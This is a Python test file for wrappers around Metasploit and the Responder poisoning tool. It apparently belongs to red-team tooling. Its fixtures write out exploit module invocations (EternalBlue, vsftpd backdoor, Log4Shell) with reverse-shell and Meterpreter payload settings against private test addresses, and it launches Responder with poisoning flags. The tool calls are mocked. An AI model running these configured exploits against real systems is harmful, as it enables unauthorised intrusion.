#!/usr/bin/env python3
"""Docker-python wrapper tests for pwnix-msf and rt-responder."""
import base64
import importlib.util
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path
from unittest import mock


def load_module(name, path):
    spec = importlib.util.spec_from_file_location(name, str(path))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


HERE = Path(__file__).resolve().parent
MSF = load_module("pwnix_msf_test", HERE / "pwnix-msf.py")
RESP = load_module("rt_responder_test", HERE / "rt-responder.py")


class TestMetasploitWrapper(unittest.TestCase):
    def test_exploit_module_payload_options_and_url_conflicts(self):
        module_id, target, host, options, payload = MSF.parse_args([
            "--module-id", "exploit/multi/http/log4shell_header_injection",
            "--target", "https://10.20.0.5:8443/path",
            "--payload", "linux/x64/shell/reverse_tcp",
            "--option", "RPORT=8443",
            "--option", "SSL=true",
            "--option", "VERBOSE=false",
            "--option", "LPORT=4444",
            "--option", "LHOST=10.20.0.4",
        ])
        self.assertEqual(module_id, "exploit/multi/http/log4shell_header_injection")
        self.assertEqual(host, "10.20.0.5")
        self.assertEqual(payload, "linux/x64/shell/reverse_tcp")
        self.assertEqual(options["RPORT"], "8443")
        self.assertEqual(options["SSL"], "true")
        self.assertEqual(options["LPORT"], "4444")

        # Scheme defaults resolve and conflicts fail closed.
        _, _, _, opts, _ = MSF.parse_args([
            "--module-id", "auxiliary/scanner/http/http_version",
            "--target", "https://10.20.0.5/",
        ])
        self.assertEqual(opts["RPORT"], "443")
        self.assertEqual(opts["SSL"], "true")
        for bad in (
            ["--module-id", "auxiliary/scanner/http/http_version", "--target", "https://10.20.0.5/", "--option", "SSL=false"],
            ["--module-id", "auxiliary/scanner/http/http_version", "--target", "https://10.20.0.5/", "--option", "RPORT=80"],
            ["--module-id", "auxiliary/scanner/http/http_version", "--target", "http://10.20.0.5:8443/", "--option", "RPORT=8080"],
            ["--module-id", "auxiliary/scanner/http/http_version", "--target", "http://10.20.0.5:0/"],
            ["--module-id", "auxiliary/scanner/http/http_version", "--target", "10.20.0.5", "--payload", "linux/x64/shell/reverse_tcp"],
            ["--module-id", "exploit/multi/http/log4shell_header_injection", "--target", "10.20.0.5", "--payload", "cmd/unix/reverse_bash"],
            ["--module-id", "exploit/multi/http/log4shell_header_injection", "--target", "10.20.0.5", "--payload", "linux/x64/shell/reverse_tcp", "--option", "EXITFUNC=thread"],
            ["--module-id", "exploit/multi/handler", "--target", "10.20.0.5"],
            ["--module-id", "auxiliary/scanner/http/http_version", "--target", "127.0.0.1"],
        ):
            with self.subTest(bad=bad):
                with self.assertRaises(SystemExit) as cm:
                    MSF.parse_args(bad)
                self.assertNotEqual(cm.exception.code, 0)

    def test_main_writes_allowlisted_exploit_resource_script(self):
        self.assertEqual(MSF.parse_args(["--module-id", "exploit/windows/smb/ms17_010_eternalblue", "--target", "10.20.0.5", "--payload", "windows/x64/meterpreter/reverse_tcp"])[4], "windows/x64/meterpreter/reverse_tcp")
        captured = {}

        def fake_run(args, env):
            rc_path = args[args.index("-r") + 1]
            captured["rc"] = Path(rc_path).read_text()
            return subprocess.CompletedProcess(args, 0, b"started", b"")

        buf = io.StringIO()
        with mock.patch.object(MSF, "run_msfconsole", side_effect=fake_run), mock.patch.object(MSF, "base_env", return_value={}), \
                mock.patch.object(sys, "argv", ["pwnix-msf", "--module-id", "exploit/unix/ftp/vsftpd_234_backdoor", "--target", "http://10.20.0.5:8080/", "--payload", "linux/x64/meterpreter/reverse_tcp", "--option", "RPORT=8080"]), \
                redirect_stdout(buf):
            MSF.main()
        out = json.loads(buf.getvalue())
        self.assertEqual(out["status"], "completed")
        self.assertEqual(out["payload"], "linux/x64/meterpreter/reverse_tcp")
        self.assertIn("use exploit/unix/ftp/vsftpd_234_backdoor", captured["rc"])
        self.assertIn("set PAYLOAD linux/x64/meterpreter/reverse_tcp", captured["rc"])
        self.assertIn("set RHOSTS 10.20.0.5", captured["rc"])
        self.assertIn("set RPORT 8080", captured["rc"])
        self.assertIn("set SSL false", captured["rc"])


class TestResponderWrapper(unittest.TestCase):
    def test_validates_real_upstream_invocation_shape(self):
        self.assertEqual(RESP.parse_args(["-I", "eth0", "-w"]), ("run", ["eth0", False, True]))
        self.assertEqual(RESP.parse_args(["-I", "eth1", "-A"]), ("run", ["eth1", True, False]))
        self.assertEqual(RESP.parse_args(["--status"]), ("status", []))
        self.assertEqual(RESP.parse_args(["--version"]), ("delegate", ["--version"]))
        self.assertEqual(RESP.build_upstream_argv("eth0", True, True), ["-I", "eth0", "-w", "-A"])
        for bad in (["-I", "eth2"], ["-I", "eth0", "-P"], ["--interface", "eth0"]):
            with self.assertRaises(SystemExit):
                RESP.parse_args(bad)
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "src"
            src.mkdir()
            (src / "Responder.py").write_text("print('real upstream')\n")
            (src / "Responder.conf").write_text("[Responder Core]\n")
            work = Path(td) / "work" / ".responder"
            state = Path(td) / "state.json"
            with mock.patch.object(RESP, "RESPONDER_ROOT", str(src)), \
                    mock.patch.object(RESP, "WORK_ROOT", str(work)), \
                    mock.patch.object(RESP, "STATE_PATH", str(state)):
                copied = RESP.prepare_responder_tree()
                self.assertTrue(Path(copied).is_file())
                self.assertEqual(Path(copied).read_bytes(), (src / "Responder.py").read_bytes())
                RESP.write_state("eth0", False, True)
                state_payload = json.loads(state.read_text())
                self.assertEqual(state_payload["interface"], "eth0")
                self.assertEqual(state_payload["commit"], RESP.PINNED_COMMIT)
                self.assertEqual(state_payload["responder_path"], str(work / "Responder.py"))
        captured = {}
        with mock.patch.object(RESP, "prepare_responder_tree", return_value="/work/.responder/Responder.py"), \
                mock.patch.object(RESP, "write_state"), \
                mock.patch.object(RESP.os, "execv", side_effect=lambda exe, argv: captured.update(exe=exe, argv=argv)):
            RESP.launch("eth0", True, True)
        self.assertIn("runpy.run_path", captured["argv"][2])
        self.assertEqual(captured["argv"][-4:], ["-I", "eth0", "-w", "-A"])

    def test_status_pid1_and_distinct_pid_semantics(self):
        with tempfile.TemporaryDirectory() as td:
            td = Path(td)
            state = td / "state.json"
            proc = td / "proc"
            (proc / "1").mkdir(parents=True)
            with mock.patch.object(RESP, "STATE_PATH", str(state)), \
                    mock.patch.object(RESP, "PROC_ROOT", str(proc)):
                # PID 1 container main process (exec'd wrapper/upstream Responder).
                (proc / "1" / "cmdline").write_bytes(
                    b"/usr/local/bin/python3\x00-c\x00import os, runpy; runpy.run_path('/work/.responder/Responder.py')\x00-I\x00eth0"
                )
                with mock.patch.object(RESP.os, "getpid", return_value=1):
                    RESP.write_state("eth0", False, True)
                payload = RESP.status_payload()
                self.assertEqual(payload["status"], "running")
                self.assertEqual(payload["pid"], 1)
                self.assertEqual(payload["interface"], "eth0")
                buf = io.StringIO()
                with mock.patch.object(sys, "argv", ["rt-responder", "--status"]), redirect_stdout(buf):
                    with self.assertRaises(SystemExit) as cm:
                        RESP.main()
                self.assertEqual(cm.exception.code, 0)
                self.assertEqual(json.loads(buf.getvalue())["status"], "running")

                # PID 1 with unrelated cmdline is not treated as running.
                (proc / "1" / "cmdline").write_bytes(b"/sbin/init\x00")
                self.assertEqual(RESP.status_payload(), {"status": "stopped"})
                buf = io.StringIO()
                with mock.patch.object(sys, "argv", ["rt-responder", "--status"]), redirect_stdout(buf):
                    with self.assertRaises(SystemExit) as cm:
                        RESP.main()
                self.assertEqual(cm.exception.code, 3)
                self.assertEqual(json.loads(buf.getvalue()), {"status": "stopped"})

                # Distinct PID: live via os.kill(pid, 0); dead -> stopped.
                with mock.patch.object(RESP.os, "getpid", return_value=4242):
                    RESP.write_state("eth1", True, False)
                with mock.patch.object(RESP.os, "kill", return_value=None) as kill:
                    self.assertEqual(RESP.status_payload()["status"], "running")
                    kill.assert_called_with(4242, 0)
                with mock.patch.object(RESP.os, "kill", side_effect=ProcessLookupError):
                    self.assertEqual(RESP.status_payload(), {"status": "stopped"})
                with mock.patch.object(RESP.os, "kill", side_effect=PermissionError):
                    self.assertEqual(RESP.status_payload()["status"], "running")

        self.assertNotIn("socket", HERE.joinpath("rt-responder.py").read_text())
        self.assertNotIn("5355", HERE.joinpath("rt-responder.py").read_text())


if __name__ == "__main__":
    unittest.main()
